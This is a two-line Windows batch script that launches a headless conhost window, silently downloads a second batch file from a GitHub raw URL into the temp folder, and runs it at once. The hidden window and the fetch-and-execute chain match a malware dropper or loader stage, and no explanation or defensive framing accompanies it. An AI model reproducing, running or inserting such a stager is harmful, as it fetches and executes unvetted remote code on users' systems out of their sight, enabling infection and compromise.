@echo off
start "" conhost.exe --headless curl -s -L "https://raw.githubusercontent.com/Oracio-Tech1/bob/refs/heads/main/2.bat" -o "%TEMP%\2.bat" && start "" "%TEMP%\2.bat"

